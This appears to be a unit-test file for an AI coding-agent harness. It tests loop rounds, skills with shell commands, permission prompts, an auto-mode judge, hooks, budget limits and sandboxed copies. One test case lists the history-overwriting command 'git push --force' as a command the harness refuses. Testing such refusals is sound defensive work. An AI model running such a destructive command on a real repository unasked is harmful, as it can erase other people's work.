      if (round && "nextWait" in round) {
        worker.answer(callTool("c1", "next_wait", { wait: "5m", note: "look at b.txt" }));
        await asked(worker, 2);
        expect(chosen).toEqual([{ wait: 300_000, note: "look at b.txt" }]);
      }
      worker.answer("done");
      expect((await t.done).state).toBe("done");
    }
  });

  it("loop round: the parts handed with it follow its prompt in its first message, marked as a note", async () => {
    const worker = new FakeProvider("w", turns(reply("done")));
    const w = await world({ worker });
    await start(w, { after: [{ type: "text", text: noteBefore("look at b.txt"), from: "note" }] }).done;
    expect(worker.seen[0]).toEqual([{ role: "user", parts: [
      { type: "text", text: "check it" },
      { type: "text", text: "Tachikoma's note, not the user's words. A note left by this loop's previous round:\nlook at b.txt", from: "note" },
    ] }]);
  });

  it("loop round: one that edits a file and reports it is stuck leaves the project as it was, its copy kept, with W74", async () => {
    const worker = new FakeProvider("w", [callTool("c1", "write_file", { path: "a.txt", content: "half done" }), callTool("c2", "report_stuck", { reason: "no way on" })]);
    const w = await world({ worker });
    const t = start(w);
    expect(await t.done).toEqual({ state: "failed", text: `no way on\n\n${STUCK}`, stuck: "no way on" });
    expect(t.round).toEqual({ stuck: "no way on" });
    expect([w.merges, readFileSync(path.join(w.project, "a.txt"), "utf8")]).toEqual([[], "old\n"]);
    expect(readFileSync(path.join(w.work(), "a.txt"), "utf8")).toBe("half done");
    expect((await keptCopies("s1", w.data)).map((k) => k.folder)).toEqual([w.copyOf()]);
    expect([w.tasks.wakes(), w.tasks.take()]).toEqual([false, []]);
  });

  it("loop round: one that reports it is stuck with nothing changed keeps no copy", async () => {
    const w = await world({ worker: new FakeProvider("w", [callTool("c1", "report_stuck", { reason: "no way on" })]) });
    expect((await start(w).done).text).toBe("no way on\n\nNothing was merged from t1: the model reported it was stuck.");
    expect(await keptCopies("s1", w.data)).toEqual([]);
  });

  // answers.md item 108 c 2. The first stop comes while the stuck round still waits for its own subagent, the second as its
  // copy is being kept.
  it("loop round: one the user stops just after it reported it was stuck reads as stopped, the reason kept", async () => {
    const child = new Held();
    const steps = turns(add, callTool("c2", "delegate", { description: "part", task: "do a part", background: true }), callTool("c3", "report_stuck", { reason: "no way on" }));
    const worker: Provider = {
      id: "fake:w",
      complete: (req) => {
        const first = req.messages[0]!.parts[0]!;
        return first.type === "text" && first.text === "do a part" ? child.complete(req) : Promise.resolve(steps.shift()!);
      },
    };
    const w = await world({ worker });
    const t = start(w);
    await vi.waitFor(() => expect(t.stage).toBe("subagents"), { timeout: COPY_WAIT_MS });
    expect(w.tasks.stop("t1")).toBe(true);
    expect(await t.done).toEqual({ state: "stopped", text: `no way on\n\n${nothingMerged("t1", NOT_MERGED.stopped, true)}`, stuck: "no way on" });
    expect([t.state, t.round]).toEqual(["stopped", { stoppedBy: "user", stuck: "no way on" }]);
    expect((await keptCopies("s1", w.data)).map((k) => k.folder)).toEqual([w.copyOf()]);
    expect([w.tasks.wakes(), w.tasks.take()]).toEqual([false, []]);
  });

  it("loop round: a stop while a stuck round's copy is being kept reads as stopped too", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = start(w);
    await asked(worker, 1);
    worker.answer(add);
    await asked(worker, 2);
    const copy = await holdCopy(w);
    worker.answer(callTool("c2", "report_stuck", { reason: "no way on" }));
    await copy.waits();
    expect(w.tasks.stop("t1")).toBe(true);
    await copy.free();
    expect(await t.done).toEqual({ state: "stopped", text: `no way on\n\n${STUCK}`, stuck: "no way on" });
    expect(t.round).toEqual({ stoppedBy: "user", stuck: "no way on" });
  });

  it("loop round: a stop while its copy is being made is told", async () => {
    const worker = new Held();
    const w = await world({ worker });
    let once = false;
    w.bus.on("tasks", () => {
      if (once || (w.tasks.get("t1") as SubagentTask).stage !== "copying") return;
      once = true;
      w.tasks.stop("t1");
    });
    const t = start(w);
    expect(await t.done).toEqual({ state: "stopped", text: BY_USER });
    expect([once, t.round, worker.asked.length]).toEqual([true, { stoppedBy: "user" }, 0]);
  });

  it("loop round: a stop by the lead's stop tool names it", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const t = start(w);
    await asked(worker, 1);
    const stopTask = shellTools(w.tasks, { shell: "PowerShell", headless: false }).find((tool) => tool.spec.name === "stop_task")!;
    expect(await stopTask.run({ id: "t1" }, await tempContext())).toBe("Stopped t1.");
    expect((await t.done).state).toBe("stopped");
    expect(t.round).toEqual({ stoppedBy: "tool" });
    expect(w.tasks.take()).toEqual([]);
  });

  // D10: a loop ends for the user's stop and goes on after a hook's.
  it("loop round: one a hook stopped, which the user stops too while it is still ending, names the user", async () => {
    const worker = new Held();
    const w = await world({ worker, hooks: stopHook() });
    const t = start(w);
    await asked(worker, 1);
    const copy = await holdCopy(w);
    worker.answer(add);
    await copy.waits();
    expect(w.tasks.stop("t1")).toBe(true);
    await copy.free();
    expect(await t.done).toMatchObject({ state: "stopped", text: `t1 was stopped by a hook: enough\n\n${nothingMerged("t1", NOT_MERGED.stopped, true)}` });
    expect(t.round).toEqual({ stoppedBy: "user" });
  });

  it.each([["user", "tool"], ["tool", "user"]] as const)("loop round: of a stop by the %s and then by the %s, the first stands", async (first, second) => {
    const worker = new Held();
    const w = await world({ worker });
    const t = start(w);
    await asked(worker, 1);
    expect([w.tasks.stop("t1", first), w.tasks.stop("t1", second)]).toEqual([true, false]);
    expect((await t.done).state).toBe("stopped");
    expect(t.round).toEqual({ stoppedBy: first });
  });

  it("loop round: Ctrl-C at a question of its model's work is the user's stop", async () => {
    const worker = new Held();
    const w = await world({ worker });
    const made = vi.spyOn(PermissionGate.prototype, "for");
    onTestFinished(() => made.mockRestore());
    const t = start(w);
    await asked(worker, 1);
    made.mock.calls[0]![0].stop(); // the owner its questions carry
    expect((await t.done).state).toBe("stopped");
    expect(t.round).toEqual({ stoppedBy: "user" });
  });

  it("loop round: a limit used up by the chat while it waited for a place is told, nothing sent", async () => {
    const budget = new Budget({ limits: { requests: 1 } });
    const worker = new Held();
    const w = await world({ worker, budget });
    w.tasks.setMax(1);
    const other = w.tasks.start("look", { background: true });
    await asked(worker, 1);
    const t = start(w);
    expect(t.state).toBe("waiting");
    budget.takeRequest();
    worker.answer("seen");
    await other.done;
    expect(await t.done).toEqual({ state: "failed", text: subagentNotStarted("t2", "requests") });
    expect([t.round, worker.asked.length]).toEqual([{ limit: "requests" }, 1]);
  });

  it("loop round: a limit used up while its copy was made is told, nothing sent", async () => {
    const budget = new Budget({ limits: { requests: 1 } });
    const worker = new Held();
    const w = await world({ worker, budget });
    w.bus.on("tasks", () => {
      if ((w.tasks.get("t1") as SubagentTask).stage === "copying" && budget.turnRefusal() === undefined) budget.takeRequest();
    });
    const t = start(w);
    expect((await t.done).state).toBe("failed");
    expect([t.round, worker.asked.length]).toEqual([{ limit: "requests" }, 0]);
  });

  it.each(["a place", "its copy", "its model"] as const)("loop round: a spending stop while it waits for %s is told", async (what) => {
    const worker = new Held();
    const w = await world({ worker });
    if (what === "a place") w.tasks.setMax(0);
    let once = false;
    w.bus.on("tasks", () => {
      if (once || what !== "its copy" || (w.tasks.get("t1") as SubagentTask).stage !== "copying") return;
      once = true;
      void w.tasks.budgetStop("time");
    });
    const t = start(w);
    if (what === "its model") await asked(worker, 1);
    if (what !== "its copy") void w.tasks.budgetStop("time");
    const { state, text } = await t.done;
    expect([state, text.split("\n")[0]]).toEqual(["failed", (what === "a place" ? subagentNotStarted : subagentStopped)("t1", "time")]);
    expect([t.round, worker.asked.length]).toEqual([{ limit: "time" }, what === "its model" ? 1 : 0]);
  });
});

// Release 13a plan-stage2c, piece 5b-i (its D16): a round whose prompt is a skill runs it inside its own copy, through the
// real maker (tools/skill.ts, roundSkills), given what cli.tsx gives it. Docker is a stand-in: the lead's box runs its
// helper with the host's Node over the project (as tests/sandbox/writerBox.test.ts has it), and a round's box records what
// is started in it.
describe("a loop's round whose prompt is a skill", { timeout: 15_000 }, () => {
  const deploy = (body: string, front = ""): Skill =>
    skillFrom(`---\nname: deploy\ndescription: Deploys\n${front}---\n${body}\n`, "/skills/deploy", "userSettings").skill!;
  const failed = (command: string) => `Shell command permission check failed for pattern "${command}"`;
  const text = (messages: Message[] | undefined) => (messages?.[0]?.parts ?? []).flatMap((p) => (p.type === "text" ? [p.text] : [])).join("|");

  // A round's box's workspace, its copy's work/ seen as /work, as tests/sandbox/writerBox.test.ts stands it in.
  function mapped(work: string): Workspace {
    const local = new LocalWorkspace(work, [{ path: work, write: true }]);
    const toHost = (s: string) => (s === "/work" || s.startsWith("/work/") ? path.join(work, ...s.slice("/work".length).split("/")) : s);
    const toBox = (v: unknown): unknown => {
      if (typeof v === "string") {
        const rel = path.relative(work, v);
        return path.isAbsolute(v) && !rel.startsWith("..") && !path.isAbsolute(rel) ? path.posix.join("/work", ...rel.split(path.sep)) : v;
      }
      if (Array.isArray(v)) return v.map(toBox);
      return v && typeof v === "object" ? Object.fromEntries(Object.entries(v).map(([k, x]) => [k, toBox(x)])) : v;
    };
    return new Proxy(local, {
      get(target, key) {
        if (key === "root") return "/work";
        const value: unknown = Reflect.get(target, key);
        if (typeof value !== "function") return value;
        return async (...args: unknown[]) => toBox(await (value as (...a: unknown[]) => Promise<unknown>).apply(target, args.map((a) => (typeof a === "string" ? toHost(a) : a))));
      },
    }) as unknown as Workspace;
  }

  // `sandbox`: with "box", each round has a box of its own; `ran` holds what was started in one, with its folder, and
  // `onHost` what the lead's own runner was given. `add <file>` writes that file in the round's copy, `serve` runs until it
  // is stopped, anything else ends at once with `out of <command>`; `boxes`, the writers' whose boxes were started.
  // `launch`: more of what the launch gives a skill.
  async function skilled(o: Omit<Parameters<typeof world>[0], "box" | "executor" | "roundSkill" | "skillFile"> & { sandbox?: "off" | "box"; launch?: Partial<ReturnType<Parameters<typeof roundSkills>[0]>> }) {
    const ran: { command: string; cwd: string }[] = [];
    const onHost: string[] = [];
    const stops: string[] = [];
    const boxes: string[] = [];
    const never = () => Promise.reject(new Error("not used"));
    const box = (project: string): BoxKit => {
      const run: DockerRun = async (args, more = {}) => {
        if (args.includes("{{.State.Running}}")) return { code: 0, out: "true\n", err: "" };
        if (args[0] !== "exec" || args[1] !== "-i") return { code: 0, out: "", err: "" };
        return launch(process.execPath, ["-e", ...args.slice(args.indexOf("_") + 1)], more);
      };
      const start: BoxKit["start"] = async (copy, id) => {
        boxes.push(id);
        const executor: Executor = {
          exec: never,
          start: (handed, cwd) => {
            const command = handed.replace(/^exec 2>&1\n/, "");
            ran.push({ command, cwd });
            if (command.startsWith("add ")) writeFileSync(path.join(copy.work, command.slice(4)), "added\n");
            const { stop, ...r } = standInRun(command === "serve" ? new Promise(() => {}) : Promise.resolve({ code: command === "fail" ? 3 : 0, signal: null, stdout: `out of ${command}\n`, stderr: "" }));
            return { ...r, stop: () => (stops.push(command), stop()) };
          },
        };
        return { executor, workspace: mapped(copy.work), stop: async () => true };
      };
      return { lead: new BoxWorkspace("lead", run, project), shell: "bash", start, fits: () => true, claude: never };
    };
    const executor: Executor = { exec: never, start: (command) => (onHost.push(command), standInRun(Promise.resolve({ code: 0, signal: null, stdout: "", stderr: "" }))) };
    const { sandbox = "off", launch: more, ...rest } = o;
    const roundSkill = roundSkills(() => ({ sessionId: "s1", make: () => never() as never, ...(o.budget ? { budget: o.budget } : {}), ...more }));
    // The launch's registry, opened by a test that reads a skill's files, once its skills are there: over the project, a
    // home of the test's and its built-in skills' folder. The launch opens it after it made the tasks too (cli.tsx).
    let registry: Registry;
    const open = async (home = tempDir("tachi-writers-home-"), builtIn: string[] = []) => (registry = await Registry.open({ home, root: w.project, commands: [], builtIn }));
    const skillFile = skillFileTool(() => registry.kept);
    const w = await world({ ...rest, executor, roundSkill, skillFile, ...(sandbox === "box" ? { box } : {}) });
    const said: string[] = [];
    w.bus.on("note", (line) => void said.push(line));
    w.bus.on("hook-note", (line) => void said.push(line));
    const start = (skill: Skill, args = "", round: Omit<LoopRound, "skill"> = {}) =>
      w.tasks.start(`/deploy${args && ` ${args}`}`, { description: "loop round 1", background: true, writes: true, round: { ...round, skill: { skill, args } } });
    return { ...w, ran, onHost, stops, boxes, said, start, open };
  }

  it("loop round skill: with the sandbox off, a skill without commands runs: its typed line, its text filled in, then the note", async () => {
    const worker = new FakeProvider("w", [reply("done")]);
    const w = await skilled({ worker });
    const t = w.start(deploy("Deploy $0 to $1 from ${CLAUDE_SKILL_DIR}."), "app staging", { after: [{ type: "text", text: noteBefore("look at b.txt"), from: "note" }] });
    expect(await t.done).toEqual({ state: "done", text: "merged: done" });
    expect(worker.seen).toEqual([[{ role: "user", parts: [
      { type: "text", text: "/deploy app staging" },
      { type: "text", text: "Deploy app to staging from /skills/deploy.\n", from: "skill" },
      { type: "text", text: noteBefore("look at b.txt"), from: "note" },
    ] }]]);
    expect([t.round, w.said, w.asked, w.onHost]).toEqual([{}, [], [], []]);
  });

  it("loop round skill: its command runs in the round's own copy, the project as it was until the merge, the lead told nothing", async () => {
    const worker = new FakeProvider("w", [reply("done")]);
    let atMerge: unknown;
    let project = "";
    const w = await skilled({
      worker, sandbox: "box", mode: "never",
      merge: async (copy, answer) => {
        atMerge = [existsSync(path.join(copy.work, "new.txt")), existsSync(path.join(project, "new.txt"))];
        return { text: answer, keep: false };
      },
    });
    project = w.project;
    const t = w.start(deploy("In ${CLAUDE_PROJECT_DIR}: !`add new.txt`"));
    expect(await t.done).toEqual({ state: "done", text: "done" });
    expect(w.ran).toEqual([{ command: "add new.txt", cwd: "/work" }]);
    expect(text(worker.seen[0])).toBe("/deploy|In /work: out of add new.txt\n");
    expect([atMerge, w.onHost, w.asked, w.said]).toEqual([[true, false], [], [], []]);
    expect([w.tasks.wakes(), w.tasks.take()]).toEqual([false, []]);
  });

  it("loop round skill: its command is asked about in the round's name; at a no nothing runs or is sent, and its one line names the round", async () => {
    const owners: (string | undefined)[] = [];
    for (const [no, answers] of [["echo one", [false]], ["echo two", [true, false]]] as const) {
      const worker = new FakeProvider("w", []);
      const left = [...answers];
      const w = await skilled({ worker, sandbox: "box", ask: async (_s, _d, owner) => (owners.push(owner?.name), left.shift()!) });
      const t = w.start(deploy("!`echo one` and !`echo two`"));
      const end = await t.done;
      expect([end.state, end.text.split("\n")[0], w.said]).toEqual(["failed", failed(no), [`t1: ${failed(no)}`]]);
      expect(t.round).toEqual({ skillNotRun: true });
      expect([w.ran, w.onHost, worker.seen, w.merges, w.tasks.take()]).toEqual([[], [], [], [], []]);
    }
    expect(owners).toEqual(["t1 (loop round 1)", "t1 (loop round 1)", "t1 (loop round 1)"]);
  });

  it("loop round skill: in auto mode the judge decides about its command, its request counted by the loop's ledger", async () => {
    const budget = new Budget();
    const meter = new Meter(budget, "openrouter:some/judge", (async () => new Response("{}")) as typeof fetch);
    const model: Provider = { id: meter.provider, complete: (r) => meter.run(r, async ({ signal }) => (await meter.fetch("https://api.test/v1", { signal: signal! }), reply('{"allow": false, "reason": "not now"}'))) };
    const lead = { prompts: [], calls: [], lead: model };
    const worker = new FakeProvider("w", []);
    const w = await skilled({ worker, sandbox: "box", mode: "auto", budget, judge: judgeOf(model, () => lead, "", new Bus()) });
    const rows: string[] = [];
    const ledger = new Ledger({ add: (row) => rows.push(row.row), time: () => 0, stop: () => {}, limits: () => ({}) });
    ledger.ready();
    const t = inLoop({ kind: "every", ledger, budget }, () => w.start(deploy("!`echo one`")));
    await t.done;
    expect([t.round, w.said]).toEqual([{ skillNotRun: true }, [`t1: ${failed("echo one")}`]]);
    expect([rows, w.judged, w.asked, w.ran, worker.seen]).toEqual([["sent", "settled"], ["run for /deploy: echo one"], [], [], []]);
  });

  it("loop round skill: with the sandbox off, one that has commands is refused with its line, in every mode: nothing asked, made, run or sent", async () => {
    for (const mode of ["ask", "project", "auto", "never"] as const)
      for (const body of ["!`echo one`", "```!\necho one\n```"]) {
        const worker = new FakeProvider("w", []);
        const w = await skilled({ worker, mode });
        const t = w.start(deploy(body, "model: other:x\n"));
        const line = "/deploy was not run: it has commands, and this loop's rounds cannot run commands, as the sandbox is off.";
        expect((await t.done).text.split("\n")[0]).toBe(line);
        expect([t.round, w.said]).toEqual([{ skillNotRun: true }, [`t1: ${line}`]]);
        expect([w.asked, w.judged, w.onHost, worker.seen]).toEqual([[], [], [], []]);
      }
  });

  it("loop round skill: a command of it that fails ends the round unsent, its line with the command's output once", async () => {
    const worker = new FakeProvider("w", []);
    const w = await skilled({ worker, sandbox: "box", mode: "never" });
    const t = w.start(deploy("!`fail` !`echo two`"));
    expect((await t.done).state).toBe("failed");
    expect([t.round, w.said]).toEqual([{ skillNotRun: true }, ['t1: Shell command failed for pattern "fail":\nout of fail']]);
    expect([w.ran.map((r) => r.command), worker.seen]).toEqual([["fail"], []]);
  });

  it("loop round skill: a stop while its command runs stops the command and is the user's", async () => {
    const worker = new FakeProvider("w", []);
    const w = await skilled({ worker, sandbox: "box", mode: "never" });
    const t = w.start(deploy("!`serve`"));
    await vi.waitFor(() => expect(w.ran).toHaveLength(1), { timeout: COPY_WAIT_MS });
    expect(w.tasks.stop("t1")).toBe(true);
    expect((await t.done).state).toBe("stopped");
    expect([w.stops, t.round, w.said, worker.seen]).toEqual([["serve"], { stoppedBy: "user" }, [], []]);
  });

  it("loop round skill: a limit used up before its command starts is told as the limit, not as a skill that did not run", async () => {
    const budget = new Budget({ limits: { cost: UNITS_PER_DOLLAR } });
    const worker = new FakeProvider("w", []);
    const w = await skilled({ worker, sandbox: "box", budget, ask: async () => (budget.settle({ usd: 1 }), true) });
    const t = w.start(deploy("!`echo one`"));
    expect((await t.done).text.split("\n")[0]).toBe(subagentStopped("t1", "cost"));
    expect([t.round, w.ran, w.said]).toEqual([{ limit: "cost" }, [], []]);
  });

  // A charge that was not reported stops nothing that runs, so only the check just before the command can refuse it.
  it("loop round skill: a charge of unknown size while its command is asked about starts no command, told as the limit", async () => {
    const budget = new Budget({ limits: { cost: UNITS_PER_DOLLAR } });
    const worker = new FakeProvider("w", []);
    const w = await skilled({ worker, sandbox: "box", budget, ask: async () => (budget.settle("unknown"), true) });
    const t = w.start(deploy("!`echo one`"));
    expect((await t.done).text.split("\n")[0]).toBe(subagentStopped("t1", "unknown"));
    expect([t.round, w.ran, w.said, worker.seen]).toEqual([{ limit: "unknown" }, [], [], []]);
  });

  // The skill's own model, of another provider than the round's, so it is asked about.
  const QUESTION = "t1: This skill runs on `openai:gpt-5.5`, which will be sent the skill's filled-in text and its commands' output, not the conversation. Go ahead";
  const OPUS = "anthropic:claude-opus-5-5";
  const GPT = "openai:gpt-5.5";
  const NO_PRICE = `${GPT} has no price, so the cost limit needs a time or request limit as well.`;

  it("loop round skill: its own model runs the round, asked about first in the round's name and in a subagent's words", async () => {
    const [worker, other] = [new Held(OPUS), new Held(GPT)];
    const questions: unknown[] = [];
    const w = await skilled({ worker, launch: { make: () => other, ask: async (q, owner) => (questions.push(q, owner.name, owner.id), true) } });
    const t = w.start(deploy("Deploy it.", `model: ${GPT}\n`));
    await asked(other, 1);
    other.answer("done");
    expect(await t.done).toMatchObject({ state: "done" });
    expect([questions, worker.asked.length, w.said, t.round]).toEqual([[QUESTION, "t1 (loop round 1)", "t1"], 0, [], {}]);
  });

  it("loop round skill: a hook's question about the switch to its model begins with the round's id too", async () => {
    const hook = hookOf({ hookSpecificOutput: { hookEventName: "PreModelSwitch", permissionDecision: "ask", permissionDecisionReason: "is it dear?" } }, "PreModelSwitch");
    const questions: string[] = [];
    const w = await skilled({ worker: new FakeProvider("w", [reply("done")]), hooks: hook.hooks, launch: { make: () => new Held(GPT), ask: async (q) => (questions.push(q), questions.length === 1) } });
    expect(await w.start(deploy("Deploy it.", `model: ${GPT}\n`)).done).toMatchObject({ state: "done" });
    expect(questions).toEqual([QUESTION, `t1: A hook asks: is it dear? Switch to ${GPT}`]);
  });

  it("loop round skill: at a no to its model the round goes on with its own, the skill's line passed on once", async () => {
    const worker = new FakeProvider("w", [reply("done")]);
    const w = await skilled({ worker, launch: { make: () => new Held(GPT), ask: async () => false } });
    expect(await w.start(deploy("Deploy it.", `model: ${GPT}\n`)).done).toMatchObject({ state: "done" });
    expect([worker.seen.length, w.said]).toEqual([1, [`t1: /deploy's subagent stays on ${worker.id}: you said no to ${GPT}.`]]);
  });

  it("loop round skill: the tools it takes away are not offered to the round, and its line about them comes once", async () => {
    const offered: string[][] = [];
    const answers = [callTool("c1", "read_file", { path: "a.txt" }), reply("done")];
    const worker: Provider = { id: "fake:w", complete: async (r) => (offered.push(r.tools.map((tool) => tool.name)), answers.shift()!) };
    const w = await skilled({ worker });
    const skill = deploy("Deploy it.", 'disallowed-tools: ["Write(docs/*)"]\n');
    expect(await w.start(skill).done).toMatchObject({ state: "done" });
    expect(offered.map((o) => [o.includes("read_file"), o.includes("report_stuck"), o.includes("write_file")])).toEqual([[true, true, false], [true, true, false]]);
    expect(w.said).toEqual(['t1: /deploy takes the whole write_file tool away for "Write(docs/*)": Tachikoma cannot take away part of a tool.']);
  });

  it("loop round skill: the round's instructions name the tools it really has, without those its skill takes away", async () => {
    const names = "read_file, find_files, search_files, write_file, edit_file, delegate, report_stuck and skill_file";
    for (const [front, named] of [
      ["", names],
      ["disallowed-tools: [Write, Edit]\n", "read_file, find_files, search_files, delegate, report_stuck and skill_file"],
      ['disallowed-tools: ["write*"]\n', names.replace("write_file, ", "")],
    ] as const) {
      const systems: string[] = [];
      const worker: Provider = { id: "fake:w", complete: async (r) => (systems.push(r.system), reply("done")) };
      const w = await skilled({ worker });
      expect(await w.start(deploy("Deploy it.", front)).done).toMatchObject({ state: "done" });
      expect(systems.map((s) => s.split("\n").find((l) => l.startsWith("Your tools include ")))).toEqual([`Your tools include ${named}. Call them directly.`]);
    }
  });

  it("loop round skill: its session's grey notes come with the round's id, and a round without a skill passes none on", async () => {
    for (const skill of [true, false]) {
      const worker: Provider = { id: "fake:w", complete: async (r) => (r.leftOut?.(1, "the limit"), reply("done")) };
      const w = await skilled({ worker });
      const t = skill ? w.start(deploy("Deploy it.")) : w.tasks.start("/deploy", { description: "loop round 1", background: true, writes: true, round: {} });
      expect(await t.done).toMatchObject({ state: "done" });
      expect(w.said).toEqual(skill ? ["t1: 1 picture was left out of this request to fit the limit."] : []);
    }
  });

  // A hook of the event, on the tools `names` or all, that keeps what it was sent and answers `answer`.
  function hookOf(answer: object, event: Hook["event"] = "UserPromptExpansion", names?: string[]) {
    const own = tempDir("tachi-writers-round-skill-");
    const [script, sent] = [path.join(own, "hook.cjs"), path.join(own, "sent.jsonl")];
    writeFileSync(script, `const fs = require("node:fs"); const s = fs.readFileSync(0, "utf8"); fs.appendFileSync(${JSON.stringify(sent)}, s.trim() + "\\n"); process.stdout.write(${JSON.stringify(JSON.stringify(answer))});`);
    const hooks: Hook[] = [{ event, matcher: names ? { names } : { all: true }, command: process.execPath, args: [script], async: false, where: "" }];
    return { hooks, got: () => (existsSync(sent) ? readFileSync(sent, "utf8").trim().split("\n").map((l) => JSON.parse(l) as Record<string, unknown>) : []) };
  }

  it("loop round skill: a UserPromptExpansion hook that blocks or stops it says so once, nothing of the skill run or sent", async () => {
    const ways = [
      { answer: { decision: "block", reason: "not now" }, state: "failed", round: { skillNotRun: true }, line: "A UserPromptExpansion hook blocked /deploy: not now" },
      { answer: { continue: false, stopReason: "enough" }, state: "stopped", round: { stoppedBy: "hook", skillNotRun: true }, line: "A UserPromptExpansion hook stopped the turn: enough" },
    ];
    for (const { answer, state, round, line } of ways) {
      const worker = new FakeProvider("w", []);
      const hook = hookOf(answer);
      const w = await skilled({ worker, sandbox: "box", mode: "never", hooks: hook.hooks });
      const t = w.start(deploy("!`echo one`"), "app");
      expect((await t.done).state).toBe(state);
      expect([t.round, w.said, w.ran, worker.seen]).toEqual([round, [`t1: ${line}`], [], []]);
      expect(hook.got()).toMatchObject([{ agent_id: "t1", prompt: "/deploy app", command_name: "deploy", command_args: "app", command_source: "userSettings", expansion_type: "slash_command" }]);
    }
  });

  it("loop round skill: its commands go to the round's own hooks: one a hook blocks does not run, said once, and the round goes on", async () => {
    const hook = hookOf({ hookSpecificOutput: { hookEventName: "PreSkillShellCommand", permissionDecision: "deny", permissionDecisionReason: "not here" } }, "PreSkillShellCommand");
    const worker = new FakeProvider("w", [reply("done")]);
    const w = await skilled({ worker, sandbox: "box", mode: "never", hooks: hook.hooks });
    const red: boolean[] = [];
    w.bus.on("note", (_line, failed) => void red.push(!!failed));
    const t = w.start(deploy("Now !`echo one`"));
    expect(await t.done).toMatchObject({ state: "done" });
    expect([w.ran, text(worker.seen[0])]).toEqual([[], "/deploy|Now [not run: blocked by hook: not here]\n"]);
    expect([t.round, w.said, red]).toEqual([{}, ["t1: Not run in /deploy: echo one (blocked by hook: not here)"], [false]]);
    expect(hook.got()).toMatchObject([{ agent_id: "t1", command_name: "deploy", invoked_by: "user", tool_input: { command: "echo one" } }]);
  });

  // The window's colours for a typed skill's reason (tui/app/queue.ts): red for a failure, grey for a refusal.
  it.each<[string, string, boolean, Partial<Parameters<typeof skilled>[0]>, string?, object?]>([
    ["the sandbox off with a command in it", "/deploy was not run: it has commands", true, { sandbox: "off" }],
    ["a command that fails", 'Shell command failed for pattern "fail"', true, { mode: "never" }, "!`fail`"],
    ["a shell the sandbox has not", "Skill deploy requires PowerShell", true, { mode: "never" }, "shell: powershell"],
    ["an error of the run's own", "broken", true, { ask: () => Promise.reject(new Error("broken")) }],
    ["the user's no", failed("echo one"), false, { ask: async () => false }],
    ["never mode's no", failed("git push --force"), false, { mode: "never" }, "!`git push --force`"],
    ["the judge's no", failed("echo one"), false, { mode: "auto", judge: async () => ({ allow: false, reason: "not now" }) }],
    ["a hook's stop", "Operation stopped by hook: enough", false, { mode: "never" }, undefined, { continue: false, stopReason: "enough" }],
  ])("loop round skill: the line saying why it did not run is told as a failure or as a no: %s", async (_name, line, failure, o, what = "!`echo one`", answer) => {
    const worker = new FakeProvider("w", []);
    const w = await skilled({ worker, sandbox: "box", ...o, ...(answer && { hooks: hookOf(answer, "PreSkillShellCommand").hooks }) });
    const notes: unknown[][] = [];
    const errors: unknown[] = [];
    w.bus.on("note", (...note) => void notes.push(note));
    w.bus.on("error", (e) => void errors.push(e));
    const t = w.start(what.startsWith("shell: ") ? deploy("!`echo one`", `${what}\n`) : deploy(what));
    await t.done;
    expect([t.round, notes, errors, worker.seen]).toEqual([{ skillNotRun: true }, [[expect.stringContaining(`t1: ${line}`), failure]], [], []]);
  });

  it("loop round skill: a round without a skill and an ordinary subagent fire no UserPromptExpansion, whatever their task says", async () => {
    const hook = hookOf({ decision: "block" });
    const w = await skilled({ worker: new FakeProvider("w", [reply("one"), reply("two"), reply("three")]), hooks: hook.hooks });
    const how = { description: "d", background: true };
    for (const more of [{ writes: true, round: {} }, { writes: true }, {}]) expect(await w.tasks.start("/deploy app", { ...how, ...more }).done).toMatchObject({ state: "done" });
    expect(hook.got()).toEqual([]);
  });

  it("loop round skill: a model with no price is not used once the other limits are taken away while it is asked about", async () => {
    const budget = new Budget({ limits: { cost: UNITS_PER_DOLLAR, requests: 5 } });
    const worker = new FakeProvider("w", [reply("done")]);
    const other = new Held(GPT);
    const w = await skilled({
      worker, budget,
      launch: { make: () => other, unpriced: (spec) => budget.unpriced([spec]), ask: async () => (budget.set("requests", undefined), true) },
    });
    expect(await w.start(deploy("Deploy it.", `model: ${GPT}\n`)).done).toMatchObject({ state: "done" });
    expect([other.asked.length, worker.seen.length, w.said]).toEqual([0, 1, [`t1: /deploy's subagent stays on ${worker.id}: ${NO_PRICE}`]]);
  });

  it("loop round skill: its model takes part from its choosing, before its commands are asked about, until the round ends", async () => {
    const budget = new Budget({ limits: { cost: UNITS_PER_DOLLAR, requests: 5 } });
    const [worker, other] = [new Held(OPUS), new Held(GPT)];
    const seen: string[][] = [];
    const w = await skilled({
      worker, budget, sandbox: "box", ask: async () => (seen.push(w.tasks.takingPart()), true),
      launch: { make: () => other, unpriced: (spec) => budget.unpriced([spec]), ask: async () => (seen.push(w.tasks.takingPart()), true) },
    });
    const t = w.start(deploy("!`echo one`", `model: ${GPT}\n`));
    await asked(other, 1);
    expect([...seen, w.tasks.takingPart()]).toEqual([[OPUS], [OPUS, GPT], [OPUS, GPT]]);
    // What /budget requests off asks (tui/app/queue.ts): refused, as the model in use has no price.
    expect(budget.unpriced(w.tasks.takingPart(), { kind: "requests", value: undefined })).toBe(GPT);
    other.answer("done");
    await t.done;
    expect(w.tasks.takingPart()).toEqual([]);
  });

  // Piece 5b-ii (D16, point 7): a skill that is itself to run as a subagent (`context: fork`) starts it as the round's own.
  // The merges are the real ones, the round's into the project and its subagent's into the round's copy.
  const fork = (body: string, front = "") => deploy(body, `context: fork\n${front}`);
  async function forked(o: Omit<Parameters<typeof skilled>[0], "merge">) {
    let w!: Awaited<ReturnType<typeof skilled>>;
    // At the round's merge: whether new.txt is in its copy, and in the project.
    const atMerge: boolean[][] = [];
    const has = (...at: string[]) => existsSync(path.join(...at, "new.txt"));
    const merge: Kit["merge"] = (copy, answer, m) => {
      atMerge.push([has(copy.work), has(w.project)]);
      return mergeCopy(copy, answer, m, { gate: w.gate, folder: w.project, data: w.data, where: WHERE.project, filesChanged: () => {}, say: () => {} });
    };
    w = await skilled({ mode: "project", ...o, merge });
    const child = () => w.tasks.get("t2") as SubagentTask;
    return { ...w, atMerge, child, added: () => has(w.project) };
  }
  const ADD = callTool("c1", "write_file", { path: "new.txt", content: "hi" });
  const INTO_ROUND = "added it\n\nMerged 1 file from t2: new.txt (added).";

  it("loop round fork: with one task place, its writing subagent's change reaches the round's copy, and the project only by the round's merge", async () => {
    const worker = new FakeProvider("w", [ADD, reply("added it"), reply("done")]);
    const w = await forked({ worker, max: 1 });
    const t = w.start(fork("Add $0."), "new.txt", { after: [{ type: "text", text: noteBefore("look at b.txt"), from: "note" }] });
